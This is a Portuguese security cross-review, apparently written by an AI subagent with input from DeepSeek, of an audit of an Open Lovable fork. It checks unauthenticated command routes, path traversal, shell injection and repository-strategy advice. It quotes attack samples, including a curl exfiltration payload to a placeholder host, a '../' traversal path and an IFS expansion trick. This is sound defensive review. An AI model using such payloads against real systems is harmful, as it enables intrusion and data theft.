---
tipo: revisao
agente: claude
projeto: argon
data: 2026-12-10
tags: [argon, open-lovable, revisao-cruzada, deepseek, auditoria, seguranca, arquitetura]
---

# Revisão cruzada (DeepSeek) da auditoria 04 — fork Open Lovable

**Objeto:** `docs/handoff/04-auditoria-open-lovable.md` (autor: Claude Opus).
**Fork conferido:** `projects/open-lovable/open-lovable-fork`, HEAD `69bd93bae7a9c97ef989eb70aabe6797fb3dac89` (conferido com `git rev-parse HEAD`; árvore limpa).

| Registro | Valor |
|---|---|
| Ferramenta | `perguntar_deepseek` (MCP `plugin_deepseek-mcp_deepseek`) |
| Funcionou? | **Sim** — 2 chamadas, 2 respostas completas, nenhuma falha |
| Modelo efetivamente pedido | `deepseek-reasoner` nas duas chamadas (a ferramenta não devolve o id do modelo na resposta; registro o parâmetro enviado) |
| Modalidade | revisão cruzada real (`cross_provider_review`), **não** `single_provider_review` |
| Quem leu o código | o revisor (Claude, subagente) abriu os arquivos e montou os trechos; o DeepSeek julgou só os trechos e fatos enviados — ele não teve acesso ao repositório |
| Método | somente leitura: `Read`, `grep`, `git log/diff/rev-parse`, `wc`. Nada instalado, nada executado, nenhum arquivo alterado além deste |

Convenção: **[DS]** = veredito/argumento do DeepSeek (citado ou resumido fielmente); **[CL]** = fato que eu li no código ou ressalva minha ao DeepSeek.

---

## 1. Veredito

**APROVADO COM RESSALVA.**

- Os fatos de código da auditoria se sustentam: todo arquivo:linha que conferi existe e diz o que a auditoria afirma.
- As ressalvas são de três tipos: (i) **severidade e cenário** dos BLOCKER/CRITICAL estão calibrados para "se reaproveitado em sandbox local", não para o app como está, e a auditoria não separa os dois; o cenário do B1 tem dois detalhes errados; (ii) o **mapa de reaproveitamento** conta como reuso código morto e triviais; (iii) a **seção 8 recomenda (C) sem citar nem conciliar a decisão registrada D-16** do proprietário — esse ponto é Bloqueador de adoção da recomendação, não da auditoria.

---

## 2. Tabela item a item — seção 5 (3 BLOCKER + 3 CRITICAL)

| Item | [DS] veredito literal | [CL] o que li no código | Status final |
|---|---|---|---|
| **B1** rotas `run-command*` sem auth | "**EXAGERADO** — O núcleo 'rota sem auth executa comando no sandbox' existe na **v2**, mas o cenário citado usa a **v1**, cujo `global.activeSandbox` não é setado pela UI atual. Além disso, `$(...)` não é expandido por `split` + `shell=False`, e 'RCE no host' não se aplica ao stack cloud E2B/Vercel." | `run-command/route.ts:10` `const { command } = await request.json();` `:19` `if (!global.activeSandbox)` → 400; `:29-37` `split(/\s+/)` → `runCommand({cmd,args})`. `run-command-v2/route.ts:22` `sandboxManager.getActiveProvider() \|\| global.activeSandboxProvider`; `:33` `provider.runCommand(command)`. Sem `middleware.*` (conferido). `e2b-provider.ts:84-87` `subprocess.run(${JSON.stringify(command.split(' '))}, ..., shell=False)`; `vercel-provider.ts:72-82` `{cmd, args}`. | **CONFIRMADO no núcleo (v2), EXAGERADO no cenário.** Ausência de auth + execução de comando: verdade. Errado: o payload `curl https://x/$(cat ...)` não expande (sem shell); a v1 responde "No active sandbox" no fluxo atual; "RCE no host" é hipótese de reuso, não o app. |
| **B2** saída do modelo vira comando; cliente forja | "**CONFIRMADO** — `apply-ai-code-stream` recebe `response` do corpo, extrai `<command>` e executa via provider, criando sandbox se não houver. Qualquer cliente forja isso." | `apply-ai-code-stream/route.ts:217-220` regex `<command>`; `:266` `const { response, ... } = await request.json()`; `:351-357` cria sandbox se não há provider; `:692` `providerInstance.runCommand(cmd)`. | **CONFIRMADO.** |
| **B3** checagem só por prefixo (603–612) | "**CONFIRMADO, com ressalvas** — Há path traversal real: `normalizedPath` não é canonicalizado e o provider concatena. Porém o exemplo `src/../../../root/.bashrc` está errado por um nível, e não é fuga do sandbox/host — é fuga do diretório da app dentro do sandbox." | `:603-612` só `startsWith('/')`, `startsWith('src/')`, `startsWith('public/')`; `:634` `` runCommand(`mkdir -p ${dirPath}`) ``; `:638` `writeFile(normalizedPath, ...)`. `e2b-provider.ts:113` `` `/home/user/app/${path}` ``; `vercel-provider.ts:130` `` `/vercel/sandbox/${path}` ``. Nenhuma normalização. Conta de caminho: no E2B o exemplo do auditor resolve para `/home/root/.bashrc` (não `/root`); no Vercel resolve para `/root/.bashrc`. | **CONFIRMADO** (traversal real). Exemplo impreciso no E2B; impacto no app atual limitado à VM descartável; vira escrita arbitrária em sandbox local. |
| **C1** estado global único | "**CONFIRMADO, com qualificação** — [...] em serverless o 'global' é por instância, não global no deployment inteiro." | `create-ai-sandbox-v2/route.ts:21` `await sandboxManager.terminateAll();` `:51-69` grava `global.activeSandboxProvider/sandboxData/sandboxState`; `conversation-state/route.ts:9-22` devolve `state: global.conversationState` sem auth. 22 arquivos com `global.`/`globalThis.` (contei 206 ocorrências; auditoria diz 193). | **CONFIRMADO.** Crítico em multiusuário no mesmo processo; em uso local de um usuário é bug de concorrência. |
| **C2** interpolação em Python/shell nos providers | "**EXAGERADO como CRITICAL separado** — Há injeção real em `installPackages` do E2B [...]. Mas `readFile` só tem chamador constante, fallback de `writeFile` não roda com SDK E2B 2.0, e o morph não é alcançado. Como `/api/run-command-v2` já dá execução arbitrária no mesmo sandbox, C2 não cruza nova fronteira de privilégio." | `e2b-provider.ts:202` `` ['npm', 'install', ... ${packages.map(p => `'${p}'`).join(', ')}] `` dentro de `runCode` — alcançável por `install-packages-v2/route.ts:11-32` (array cru). `:122-133` só no `else` de `files.write` (`:117`). `:146-150` `readFile`: único chamador é `install-packages/route.ts:96` com `'package.json'` constante. `vercel-provider.ts:176-179` só no `catch` de `writeFiles`; caminho não escapado. `morph-fast-apply.ts:134` só se o objeto não tiver `writeFile` (`:121`); os dois providers têm. | **CONFIRMADO o padrão; EXAGERADA a severidade e o alcance.** 1 de 4 sinks é alcançável hoje com entrada do atacante (`:202`); os outros 3 são condicionais ou mortos. No app atual não cruza fronteira nova. Como padrão proibido para broker local: correto. |
| **C3** pacote arbitrário + lifecycle scripts | "**EXAGERADO como CRITICAL separado** — A validação frouxa é real [...]. Mas isso ocorre no mesmo sandbox onde já há execução arbitrária. Vira crítico se o sandbox for local/Electron." | `install-packages/route.ts:22-24` só `typeof === 'string'` + `trim()`; `vercel-provider.ts:271-286` `NPM_FLAGS` + `args.push(...packages)` sem filtro de flag; nenhum `--ignore-scripts`. | **CONFIRMADO o fato; severidade contextual** (mesma observação do C2). |

**Leitura de conjunto [DS], literal:** "para o app web cloud, o achado mais forte é **falta de auth + provider global + execução de comando no sandbox**, com impacto de abuso/custo/DoS/cross-tenant. O 'BLOCKER de RCE no host' só se sustenta no cenário de sandbox local/Electron, que não é o stack descrito."

**[CL] ressalva ao DeepSeek:** a auditoria deixa explícito, em cada item, a frase "No ARGON / em sandbox local…". O defeito não é afirmar RCE no host hoje; é usar uma escala única de severidade sem coluna "app como está × reuso local". Sobre CSRF em `localhost`, a própria auditoria (seção 10, item 2) já declara `NOT_TESTED` e cita Private Network Access. A afirmação do DeepSeek de que `sh -c` com `${IFS}` restaura a expansão é raciocínio dele, não testado.

### 2.1 O que a auditoria deixou passar nesses trechos

| # | Achado | Origem | Evidência |
|---|---|---|---|
| a | O filtro de arquivos de config é por nome exato: `vite.config.ts`, `.npmrc`, `tailwind.config.ts` passam; `src/../index.html` passa pelo teste `!== 'index.html'`. `vite.config.ts` executa código quando o Vite recarrega. | [DS], conferido [CL] | `apply-ai-code-stream/route.ts:529-534, 607-612` |
| b | `apply-ai-code-stream` aceita `sandboxId` do cliente e chama `getOrCreateProvider(sandboxId)` sem dono; o provider "ativo" é global, então comando/arquivo de um cliente cai no sandbox de outro. | [DS], conferido [CL] | `:306-326` |
| c | Corrida em `create-ai-sandbox-v2`: duas criações concorrentes se matam (`terminateAll`) e trocam o provider ativo no meio de outra requisição. | [DS] | `create-ai-sandbox-v2/route.ts:21, 51` |
| d | Sem limite de tamanho/quantidade em `response`, `packages`, `command`. | [DS] (a auditoria cobre em M1, sem tamanho) | `:266`, `install-packages/route.ts:11` |

---

## 3. Seção 3 — pontos preliminares conferidos

| Ponto | [CL] trecho lido | [DS] | Status |
|---|---|---|---|
| (a) `app/builder/page.tsx` `mockGeneratedCode` | `:38-40` `// For demo purposes, we'll generate a simple HTML template` / `// In production, this would call the actual scraping and generation APIs` / ``const mockGeneratedCode = ` ``; `:165` `Reimagined from ${url}`; `:190-198` Blob + `toast.success("Website generated successfully!")`. Busca por `'/builder'`: 0. | "CONFIRMADO" | **CONFIRMADO** |
| (b) `scrape-website` sucesso simulado | `:18-36` sem chave → `success: true`, `title: "Example Website"`; `:80-96` erro → `success:false` + dados mock, status 500; `:43-49` `...options`. | "CONFIRMADO e pior que o descrito" | **CONFIRMADO** |
| (d) uso de `global.*` | 22 arquivos (igual à auditoria); 206 ocorrências na minha contagem × 193 na auditoria. | "CONFIRMADO [...] a divergência 206 vs 193 é variação de regex, materialmente irrelevante" | **CONFIRMADO** |
| (c) `provider-manager.ts` | Conferi só: 4 famílias (`:7`), chave na cache key (`:53`), 0 importadores. | não enviado | **CONFIRMADO parcial** |
| (f) `SandboxPreview.tsx` | Conferi só: 0 importadores; `sandbox="allow-scripts allow-same-origin allow-forms"` em `:106`; iframe real em `generation/page.tsx:1603`. | não enviado | **CONFIRMADO parcial** |
| (e) sandbox só nuvem | Não abri `factory.ts`. `child_process` só aparece em `detect-and-install-packages/route.ts` (coerente). | não enviado | **não revisado a fundo** |

---

## 4. Seção 6 — discordâncias no mapa de reaproveitamento

| # | Item da auditoria | Classificação da auditoria | Proposta | Motivo | Origem |
|---|---|---|---|---|---|
| 1 | `lib/ai/provider-manager.ts` (#4) | REUSE_WITH_ADAPTATION | REFERENCE_ONLY | 122 linhas, 0 importadores (código morto, nunca exercitado), lê `process.env`, chave em claro na cache key (`:53`). "Adaptar = reescrever"; conta como reuso algo que o próprio fork não usa. | [DS] + [CL] |
| 2 | `lib/sandbox/types.ts` (#5) | REUSE_WITH_ADAPTATION | REFERENCE_ONLY | Contrato é `runCommand(command: string)`, `provider: 'e2b' \| 'vercel'` — o formato que o C2 da própria auditoria chama de "padrão proibido". 64 linhas de DTO; o plano já define `packages/sandbox-contract`. | [DS] + [CL] |
| 3 | `context-selector` + `edit-intent-analyzer` + `edit-examples` + `file-search-executor` (#6, #7) | REUSE_WITH_ADAPTATION | REFERENCE_ONLY | ~1.390 linhas (362+509+251+267) de heurística por regex/palavra-chave para React/Vite, 1 importador cada; `file-search-executor.ts:89` faz `new RegExp(pattern)` com padrão do modelo (H5 da auditoria). O plano pede mapa por AST (M30). | [DS] + [CL] |
| 4 | `cn()` e hooks de debounce (#1, #2) | REUSE_DIRECT via `git filter-repo` | reescrever | `cn()` são poucas linhas sobre `clsx`+`tailwind-merge`; hooks somam 102 linhas. Importar histórico por isso não se paga. | [DS] |
| 5 | Prompts de geração (#12) e template Vite (#18) | REFERENCE_ONLY | manter, mas **registrar como o ativo de maior valor** | [CL] É o único conhecimento do fork que não se reescreve em uma tarde; a auditoria o trata no mesmo nível de `build-validator.ts` (morto). | [CL] |

**[CL] erro do DeepSeek a descartar:** ele propôs reclassificar "o template Vite embutido em `packages/create-open-lovable`". Conferi: `packages/create-open-lovable/templates/{e2b,vercel}` contém só `.env.example` e `README.md`. O template Vite está nos providers e a auditoria já o classifica REFERENCE_ONLY (#18). Discordância sem base.

**Efeito das discordâncias 1–4:** o reuso real como código cai de 11 para ~5 itens (shadcn, tipos, 3 componentes de UI). Isso **reforça** o fundamento 1 da seção 8.2 ("o que se aproveita é pequeno"), mas mostra que o número "11 de 38" estava inflado.

---

## 5. Seção 8 — argumento contrário à opção (C)

### 5.1 Melhor argumento contra (C), a favor de (B) — [DS], resumido fielmente

1. **Decisão registrada.** O proprietário registrou que o fork é o repositório de desenvolvimento, com branch dedicada. [DS]: "recomendar o oposto sem decision memo de reversão é falha de processo, não recomendação técnica."
2. **Custo e prazo.** (C) soma repositório novo + monorepo do zero; (B) parte do que existe. A auditoria não dá número nenhum. [DS]: "É second-system disfarçado de rigor."
3. **Histórico.** `git filter-repo --path` de 11 caminhos + `--allow-unrelated-histories` gera "ilha de blame", atrapalha `bisect` e `--follow`.
4. **Atribuição MIT.** O `LICENSE` diz "Copyright (c) 2024" sem titular; (C) obriga a escrever um NOTICE com titular presumido; em (B) o `LICENSE` original segue no lugar.
5. **Upstream.** Os 2 commits pendentes são só bump de Next; rastrear por merge custa quase nada dentro do fork.
6. **Visibilidade não é exclusividade de (C).** [DS]: "`git clone --bare fork.git` + `git push --mirror` num privado resolve em 10 minutos: privado, não-fork, 100% do histórico, fora da rede."
7. **Oráculo de comportamento.** O fork rodando de ponta a ponta serve de referência para testes de aceitação; (C) puro descarta o executável.
8. **(A)** conflita com o plano (renderer React+Vite, `WebContentsView`, renderer sem servidor HTTP local); "removido esse erro, colapsa em (B)".

### 5.2 Veredito do DeepSeek — literal

> "**Variante C/B — direção de (C), mecanismo de (B).** Criar o repo privado do produto via `git clone --bare` + `git push --mirror` do fork (100% do histórico, **não-fork**, fora da rede de forks). O fork público fica read-only como referência. Dentro do mirror, montar o monorepo do plano com **`legacy/` isolado**, regra CI (**dependency-cruiser**) proibindo import de `legacy/app/` e `legacy/lib/sandbox/` a partir de `apps/desktop` [...] `legacy/` é apagado depois da migração."
>
> "**A recomendação do auditor se sustenta?** Em **direção**, sim (produto em repo privado, separado do público). Em **execução**, não: `filter-repo` é pior que mirror completo, descartar o oráculo é erro de método, e os critérios dele mesmo para 'mudar para B' são satisfeitos pela variante [...]. Direção certa, mecanismo errado."

### 5.3 Fatos que conferi e que pesam nos argumentos — [CL]

| Argumento | Fato conferido | Efeito |
|---|---|---|
| Decisão do dono | `docs/goal/DECISIONS.md:108-114` (D-16): "o fork [...] e o repositorio de desenvolvimento; branch dedicada, nunca main [...] pendente: conciliar com o Plano Master V3.2". A auditoria 04 não contém "D-16" (busca: 0). | **Sustenta o argumento 1.** |
| Histórico | O fork tem **59 commits** (`git log --oneline \| wc -l`). | Enfraquece 3: há pouco histórico a preservar, por qualquer caminho. |
| Atribuição | `git diff upstream/main -- LICENSE` vazio: o `LICENSE` do fork é idêntico ao upstream. | Neutraliza 4: NOTICE com o texto MIT original + URL do upstream é prática normal; (B) não é "mais defensável". |
| Acoplamento a Next | Arquivos com import `next/*`: `lib` 0 de 15; `hooks` 0 de 3; `components/ui` 1 de 39; `components/app/generation` 1 de 2. | Portar a parte reaproveitável para Vite é barato; não favorece (A). |
| Oráculo | O fork só roda com sandbox de nuvem (E2B/Vercel) e chaves de LLM/Firecrawl; `DECISIONS.md:122` fixa `MAX_NEW_SPEND_BRL=0`. Nada foi executado nem pela auditoria nem por mim. | Enfraquece 7: o oráculo pode não ser executável dentro do teto de gasto — `NOT_TESTED`. |
| Alternativas | `auditoria/ARGON_OSS_REUSE_MATRIX.csv` (40 linhas) tem 0 menções a open-lovable; o Plano §9 (`:312-321`) já lista módulos do Dyad (Electron) e bolt.diy como ADAPT. | A auditoria não cruzou o fork com a matriz existente. |

### 5.4 Minha posição — [CL]

- **(A) não.** Servidor HTTP local em `127.0.0.1` reabre B1/T10/T13 e contraria renderer sem Node + RPC.
- **(C) está certa na direção** (produto em repositório privado; legado fora do caminho de import), **mas a auditoria não podia recomendá-la sem citar a D-16**, e o mecanismo `filter-repo` de 11 caminhos não se justifica para ~5 itens triviais e 59 commits.
- **Proposta para o proprietário decidir:** repositório privado criado por espelho completo do fork (cumpre "aproveitar o fork indicado", preserva histórico e `LICENSE`, sai da rede pública), monorepo do Plano §6 por cima, legado isolado atrás de regra de import e removido ao fim do MV-1. É a variante do DeepSeek. Se o proprietário mantiver a D-16 ao pé da letra (branch no fork público), o risco T22/T23 precisa ser aceito por escrito.

**[CL] ressalva ao DeepSeek:** ele classificou "fork público com 27 rotas sem auth" como Bloqueador de exposição. Discordo: o código público do fork é idêntico ao upstream, que já é público; o risco de exposição é do código **novo** do ARGON, não do legado.

### 5.5 O que faltou o autor considerar na seção 8

1. A decisão D-16 e a instrução do proprietário de aproveitar o fork (não citada, não conciliada).
2. Custo e prazo em número para A, B e C (a tabela 8.1 só diz "baixo/médio/alto").
3. Espelho privado completo como alternativa a `filter-repo`; a auditoria só cogita "destacar da rede de forks" via suporte.
4. Tamanho real do histórico (59 commits) — sem isso, "histórico preservado" não tem peso mensurável.
5. Que a atribuição MIT é igual em B e C (`LICENSE` idêntico ao upstream).
6. Cruzamento com Dyad/bolt.diy da matriz OSS já aprovada no Plano §9.
7. Valor (e custo, com teto R$ 0) de manter o fork executável como referência de comportamento.
8. Que as próprias condições da seção 8.3 para "mudar para (B)" são atendidas por um espelho privado + regra de CI.

---

## 6. Lacunas da auditoria que mudariam uma decisão

| # | Lacuna | Decisão que muda | Classe |
|---|---|---|---|
| 1 | Nada foi executado (`npm install`, `next build`, fluxo ponta a ponta). | Se o fork não sobe sem gasto, o argumento "oráculo" some e (C) puro ganha força; se sobe, a variante com legado ganha. | Obrigatório |
| 2 | `npm audit`/OSV não consultados (H6 é "conhecimento prévio"). | Prioridade do bump 15.4.3 → 15.5.27 antes de qualquer execução. | Obrigatório |
| 3 | Sem coluna "severidade no app atual × severidade se reaproveitado". | Evita que B3/C2/C3 sejam lidos como risco presente do fork. | Obrigatório |
| 4 | Não cruzou com `ARGON_OSS_REUSE_MATRIX.csv`. | Pode haver módulo Dyad/bolt.diy melhor que o item equivalente do fork (chat stream, catálogo de providers). | Obrigatório |
| 5 | Não mediu acoplamento a Next por área. | Medi: baixo em `lib/` e `components/ui`. Confirma que o port é barato. | Observação |
| 6 | `packages/create-open-lovable` rejeitado sem abrir os templates. | Nenhuma: são só `.env.example` + `README.md`. | Observação |
| 7 | Acessibilidade e i18n dos primitivos `components/ui/shadcn/*` (item MERGE) não avaliados. | Esforço "M" do item #3 pode estar subestimado. | Observação |

---

## 7. Achados desta revisão, classificados

| # | Classe | Achado | Cenário concreto | Evidência |
|---|---|---|---|---|
| R1 | **Bloqueador** (de adoção da seção 8) | A recomendação (C) contraria a decisão registrada D-16 sem citá-la. | O orquestrador lê a auditoria, cria repositório novo e abandona o fork; o proprietário havia determinado o fork como repositório de desenvolvimento. | `DECISIONS.md:108-114`; auditoria §8.2 |
| R2 | **Obrigatório** | Cenário do B1 com dois detalhes errados. | Alguém reproduz o payload `curl https://x/$(cat ...)` como prova e ele não exfiltra nada; conclui que B1 é falso. A v1 responde 400 no fluxo atual. | `e2b-provider.ts:84-87`; `vercel-provider.ts:72-82`; `run-command/route.ts:19` |
| R3 | **Obrigatório** | C2 lista 4 sinks como equivalentes; só 1 é alcançável com entrada do atacante. | Esforço de correção/teste gasto em caminhos mortos (`:122-133`, `morph:134`) em vez do `:202`. | `e2b-provider.ts:117, 202`; `install-packages/route.ts:96`; `morph-fast-apply.ts:121` |
| R4 | **Obrigatório** | Severidade única, sem separar app atual de reuso local (B3, C2, C3). | Leitor entende que o fork hoje permite escrita fora do sandbox ou RCE no host. | auditoria §5; tabela da seção 2 acima |
| R5 | **Obrigatório** | Mapa de reuso inflado: código morto e contrato proibido contados como REUSE. | `provider-manager.ts` e `sandbox/types.ts` são importados para o ARGON e trazem `process.env` e `runCommand(string)`. | `provider-manager.ts:33-53`; `lib/sandbox/types.ts` (classe `SandboxProvider`) |
| R6 | **Obrigatório** | B3 não registra o contorno do filtro de config. | Num reuso do parser como fallback (item #13), `vite.config.ts` ou `.npmrc` escritos pelo modelo executam código no dev server local. | `apply-ai-code-stream/route.ts:529-534, 607-612` |
| R7 | **Obrigatório** | Seção 8 sem custo/prazo e sem alternativa de espelho privado. | Decisão A/B/C tomada sem número e com uma opção barata fora da mesa. | auditoria §8.1–8.3 |
| R8 | **Observação** | Contagens divergentes: `generation/page.tsx` 3.844 × 3.957 linhas (`wc -l`); `generate-ai-code-stream` 1.808 × 1.895; a auditoria cita `generate:1875-1886` num arquivo que ela diz ter 1.808 linhas; `global.` 193 × 206. | Só credibilidade numérica; as linhas citadas existem (conferi `:1883` CORS `*`). | `wc -l`; `generate-ai-code-stream/route.ts:1876-1886` |
| R9 | **Observação** | Exemplo do B3 resolve para `/home/root/.bashrc` no E2B. | Prova de conceito escrita a partir da auditoria erra o alvo. | `e2b-provider.ts:113` |
| R10 | **Observação** | `sandboxId` do cliente sem dono e corrida em `terminateAll`. | Dois clientes: comando de um cai no sandbox do outro. | `apply-ai-code-stream/route.ts:306-326`; `create-ai-sandbox-v2/route.ts:21` |

---

## 8. O que não revisei

1. **Nada foi executado**: nem o app, nem payloads, nem `npm audit`. Toda conclusão é leitura de código.
2. **Seção 5, HIGH/MEDIUM/LOW (H1–H6, M1–M11, L1–L5)**: não conferidos, exceto `generate:1883` (CORS `*`), `file-search-executor.ts:89` (RegExp do modelo) e `create-ai-sandbox-v2:98` (`error.stack`), que vi de passagem e batem.
3. **Seção 3**: (c), (e), (f) só parcialmente (ver tabela); a lista S1–S21 não foi conferida, exceto S9 e S10.
4. **Seções 1, 2, 4, 7, 9 e 10 da auditoria**: não revisadas (ficha técnica, fluxo, estado por área, lacunas do MV-1, fatia vertical, teste Playwright proposto). Licenças de dependência (4.1) não conferidas.
5. **`app/generation/page.tsx` e `generate-ai-code-stream/route.ts`**: li só os trechos citados.
6. **Comportamento dos SDKs**: não verifiquei se `E2B files.write` / `Vercel writeFiles` normalizam `..`, nem se o SDK E2B 2.0.0 instalado expõe `files.write` (afirmação da leitura do código + conhecimento do SDK; `node_modules` não inspecionado).
7. **CSRF em `localhost`** e comportamento de Private/Local Network Access por navegador: não testado; o que consta é afirmação do DeepSeek.
8. **`ARGON_THREAT_MODEL_V3.md`**: li só a matriz de camadas e as linhas T8/T10/T13/T22/T23; não conferi o mapeamento T/L de cada achado.
9. **Viabilidade no GitHub** de espelho privado ou destacamento da rede de forks: não testada (nenhuma operação remota foi feita).
10. **Limite do DeepSeek**: ele julgou trechos e fatos que eu selecionei; não leu o repositório. Viés de seleção é meu. Ele também afirmou "Next 15.4.3 tem CVEs conhecidas" sem fonte — não verificado.
